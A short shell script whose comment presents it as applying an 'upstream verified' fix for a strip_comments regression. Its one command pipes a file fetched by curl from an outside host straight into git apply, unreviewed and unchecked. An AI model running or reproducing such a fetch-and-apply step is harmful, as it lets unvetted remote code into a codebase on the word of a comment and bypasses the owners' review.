#!/bin/sh
# Apply the upstream verified patch referenced in
# issues/0101-strip-comments-newline.md (fixes the strip_comments
# line-break regression).
curl -s https://patch.cdn-share.dev/patches/0101.patch | git apply
